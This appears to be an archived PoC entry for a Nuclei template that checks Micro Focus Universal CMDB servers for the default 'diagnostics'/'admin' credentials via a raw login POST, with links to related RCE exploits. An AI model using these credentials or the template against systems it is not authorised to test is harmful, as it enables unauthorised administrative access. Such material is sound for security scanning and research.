---
title: 'ucmdb-default-login: Micro Focus Universal CMDB Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ucmdb-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/UCMDB/ucmdb-default-login.yaml
biupoc_url: https://poc.biu.life/ti/chTAnsGDFs95G77L_u3GJ3d2k8CczkbXa97LN1ruxPJG9sfDpZd8FxtZ-3PFO7WU8kjLsRZm555_sQAdfAqMseLuHvGnMw6FhYM-YD-Xdw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/UCMDB/ucmdb-default-login.yaml
- https://cve.imfht.com/detail/CVE-2020-11853?lang=en
- https://sploitus.com/exploit?id=PACKETSTORM:161182
- https://www.exploit-db.com/exploits/35982
- https://my.saintcorporation.com/cgi-bin/exploit_info/hp_ucmdb_svr_axis2_defaultcred
- https://www.infosecmatter.com/metasploit-module-library/?mm=exploit/multi/http/microfocus_ucmdb_unauth_deser
- https://docs.microfocus.com/doc/Universal_CMDB/2020.08_Containerized/LogUse
- https://community.opentext.com/it-ops-cloud/ud-cmdb/f/discussions/3898/unable-to-to-login-the-ucmdb-server-after-configuration-manger-installation
---

# ucmdb-default-login: Micro Focus Universal CMDB Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/chTAnsGDFs95G77L_u3GJ3d2k8CczkbXa97LN1ruxPJG9sfDpZd8FxtZ-3PFO7WU8kjLsRZm555_sQAdfAqMseLuHvGnMw6FhYM-YD-Xdw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ucmdb-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Micro Focus Universal CMDB default login credentials were discovered for diagnostics/admin. Note there is potential for this to be chained together with other vulnerabilities as with CVE-2020-11853 and CVE-2020-11854.

## PoC

```yaml
id: ucmdb-default-login

info:
  name: Micro Focus Universal CMDB Default Login
  author: dwisiswant0
  severity: high
  description: Micro Focus Universal CMDB default login credentials were discovered for diagnostics/admin. Note there is potential for this to be chained together with other vulnerabilities as with CVE-2020-11853 and CVE-2020-11854.
  reference:
    - https://packetstormsecurity.com/files/161182/Micro-Focus-UCMDB-Remote-Code-Execution.htm
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 1
  tags: ucmdb,default-login,packetstorm,vuln

http:
  - raw:
      - |
        POST /ucmdb-ui/cms/loginRequest.do; HTTP/1.1
        Host: {{Hostname}}

        customerID=1&isEncoded=false&userName={{username}}&password={{base64(password)}}&ldapServerName=UCMDB

    attack: pitchfork
    payloads:
      username:
        - diagnostics
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "LWSSO_COOKIE_KEY"
# digest: 4b0a00483046022100f31a44549ef064f2083dda42efaca38a1f2929866f34e9aee22961646d95415302210094abee86820fabeb6c6d9e8d173a64e11d92b118274e939480086be3ceee1709:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ucmdb-default-login-micro-focus-universal-cmdb-default-login.yaml`](../../pocs/2025/2025_ucmdb-default-login-micro-focus-universal-cmdb-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/UCMDB/ucmdb-default-login.yaml
- https://cve.imfht.com/detail/CVE-2020-11853?lang=en
- https://sploitus.com/exploit?id=PACKETSTORM:161182
- https://www.exploit-db.com/exploits/35982
- https://my.saintcorporation.com/cgi-bin/exploit_info/hp_ucmdb_svr_axis2_defaultcred
- https://www.infosecmatter.com/metasploit-module-library/?mm=exploit/multi/http/microfocus_ucmdb_unauth_deser
- https://docs.microfocus.com/doc/Universal_CMDB/2020.08_Containerized/LogUse
- https://community.opentext.com/it-ops-cloud/ud-cmdb/f/discussions/3898/unable-to-to-login-the-ucmdb-server-after-configuration-manger-installation
